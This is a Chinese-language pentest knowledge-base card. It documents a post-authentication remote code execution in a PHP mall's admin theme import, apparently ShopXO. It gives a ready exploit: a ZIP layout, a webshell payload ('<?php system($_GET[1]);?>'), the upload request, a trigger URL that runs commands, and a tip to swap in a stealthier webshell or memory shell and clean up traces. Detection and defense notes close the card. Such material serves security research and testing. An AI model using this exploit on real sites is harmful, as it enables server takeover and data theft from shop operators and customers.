---
id: web-generic-file-upload-php-mall-theme-zip-html-template-php-rce
title: PHP 商城后台主题包上传：.php 被扩展名黑名单拦截，_html_ 模板 .html 内嵌 PHP 经模板渲染执行
type: scenario
domain: web
path: web/generic/file-upload
technique: mall-theme-zip-html-template-embedded-php-rce
tags:
- php
- cms
- mall
- file-upload
- zip
- template
- webshell
- post-auth
- blacklist-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1044
  verified_at: '2026-12-10T14:47:43+08:00'
  notes: 已对照原文与10张图片核对；主题ZIP按_html_前缀落盘至模板目录、.php被exclude_ext拦截、.html中PHP经模板渲染执行，上传成功响应与agreement路由whoami回显均与原文一致；验证时修正标题语义反转（原写php在黑名单外，应为被拦截），已同步staging
url: /docs/web/generic/file-upload/web-generic-file-upload-php-mall-theme-zip-html-template-php-rce/
draft: false
kb_aliases:
- 主题包上传 getshell
- _html_ 模板上传
- 模板 .html 内嵌 PHP
- 扩展名黑名单绕过 getshell
- ShopXO 主题上传
---

## 一句话结论

某 PHP 商城后台的「主题导入」接受 ZIP 包并按条目名中的 `_html_`/`_static_` 前缀把文件解压到站点模板/静态目录，虽用扩展名黑名单阻止 `.php` 落地，但模板引擎渲染的 `.html` 模板文件在被 include 时同样会解析 `<?php ... ?>`；攻击者把 `_html_/default/agreement/index.html`（内容 `<?php system($_GET[1]);?>`）打进 ZIP 上传，再访问对应路由 `/?s=agreement/index/&1=whoami` 即执行命令。

## 原理

- **上传入口与校验**：后台 `themeadmin/upload` → `ThemeAdminUpload()` 先做上传错误检查，再用 `$_FILES['theme']['type']` 与 `ZipExtTypeList()` 比较判断「是不是 ZIP」；MIME 由客户端提供，构造 `application/x-zip-compressed` 即可通过。随后交给 `ThemeAdminUploadHandle()` 解包。
- **解压落盘规则**：处理器要求 `_html_`、`_static_` 目录可写；遍历 ZIP 条目，跳过名称含 `/.`、`__` 的条目；只要条目名包含 `_html_` 或 `_static_`，就把前缀替换为站点模板/静态目录并 `file_put_contents` 写入，`mkdir(..., 0777, true)`；扩展名在 `$exclude_ext` 黑名单中的条目（如 `.php`）被跳过。`config.json` 只是用于读取主题名做合法性检查，缺失也不影响解压。
- **为什么 .html 能执行 PHP**：这套系统的模板文件是 `.html`，运行时由 PHP 模板引擎 `include` 编译；PHP 引擎解析文件内容时只认 `<?php ?>` 标签，与文件扩展名无关。因此被黑名单放过的 `.html` 一旦写入模板目录，访问对应路由就会执行其中的 PHP 代码。
- **路由映射**：ZIP 内 `_html_/default/agreement/index.html` 落盘为 `app/index/view/default/agreement/index.html`；请求 `/?s=agreement/index/` 时框架加载该模板，附带的 GET 参数 `1` 被 `$_GET[1]` 取到，`system` 执行并回显。
- **边界**：需要已登录后台的会话（管理员）；原文以「某开源商城」代称，环境路径显示分析样本为 ShopXO v6.5.0（测试环境版本，非受影响区间声明）。原文未做动态复跑的说明，但给出了上传请求、安装成功响应与 `whoami` 回显。

## 触发条件

- 攻击者已取得商城后台管理员会话（弱口令、盗用 Cookie 等）。
- 后台主题导入功能可用，站点 `_html_`/`_static_` 目录对 Web 进程可写。
- 模板目录中的 `.html` 由 PHP 模板引擎 include（该商城默认架构如此），且上传黑名单未覆盖 `.html` 或对模板内容做 PHP 标签过滤。

## 利用步骤

1. 确认后台主题导入端点（形如 `/admin<随机后缀>.php?s=themeadmin/upload&system_type=default`）与表单字段名 `theme`。
2. 构造 ZIP：包含目录条目 `_html_/default/`、`_html_/default/agreement/` 与文件 `_html_/default/agreement/index.html`，文件内容为 `<?php system($_GET[1]);?>`。
3. 以管理员会话 multipart 上传 ZIP（filename 任意 `.zip`，Content-Type 用 `application/x-zip-compressed`），响应 `{"msg":"安装成功","code":0}` 表示落盘成功。
4. 访问 `http://<target>/?s=agreement/index/&1=whoami`，页面回显命令输出即 RCE。
5. 将 payload 换成更隐蔽/完整的 Webshell 或内存马，并清理上传文件与主题记录（授权测试范围内）。

## PoC

```http
POST /admin<random>.php?s=themeadmin/upload&system_type=default HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="theme"; filename="theme.zip"
Content-Type: application/x-zip-compressed

<ZIP: _html_/default/agreement/index.html 内容为 <?php system($_GET[1]);?> >
------WebKitFormBoundaryXXXX--
```

```text
# ZIP 内条目路径
_html_/default/agreement/index.html   ->   app/index/view/default/agreement/index.html

# 触发
GET /?s=agreement/index/&1=whoami HTTP/1.1
# 回显 whoami 结果 => RCE
```

关键代码逻辑（示意）：

```php
// 只按扩展名黑名单跳过，未检查模板内容
if(isset($info['extension']) && in_array(strtolower($info['extension']), self::$exclude_ext)) continue;
...
$new_file = str_replace($dir_key.'/', '', $dir_value.$file); // _html_ -> 模板目录
file_put_contents($new_file, $file_content);
```

## 变体与关联

- 与 [[web-generic-file-upload-opensns-admin-theme-zip-upload-webshell]]、[[web-generic-file-upload-yuyuecms-plugin-theme-zip-unzip-webshell]] 的差异：那些是黑名单缺失导致 `.php` 直接落地；本卡 `.php` 会被拦，靠 `.html` 模板被 include 解析 PHP 绕过，属于「扩展名黑名单 + 模板渲染」组合。
- 与 [[web-generic-file-upload-emlog-template-zip-header-php-rce]] 的差异：EMLOG 是包结构校验宽松导致 `.php` 落地；本卡不落 PHP 文件。
- 通用思路：凡「上传过滤按扩展名黑名单 → 文件写入模板/视图目录 → 引擎 include 渲染」的功能（主题、模板、邮件模板、语言包），都应验证非 PHP 后缀文件中的 PHP 标签是否被执行。
- 关联：路由参数直达模板（`?s=<controller>/<action>`）意味着落地路径与访问路径可预测，进一步降低利用门槛。

## 检测与防御

- 检测：主题 ZIP 中出现 `.html` 等非脚本后缀但含 `<?php`、`<?=`、`<%` 等标签的文件；模板目录出现异常新增/修改的模板；后台主题导入日志异常。
- 防御：上传包内文件做内容检测（拒绝任何 PHP 标签）与白名单后缀；模板渲染前对模板文件做签名/只读保护；后台导入功能二次认证与审计；模板目录禁止运行期写入。
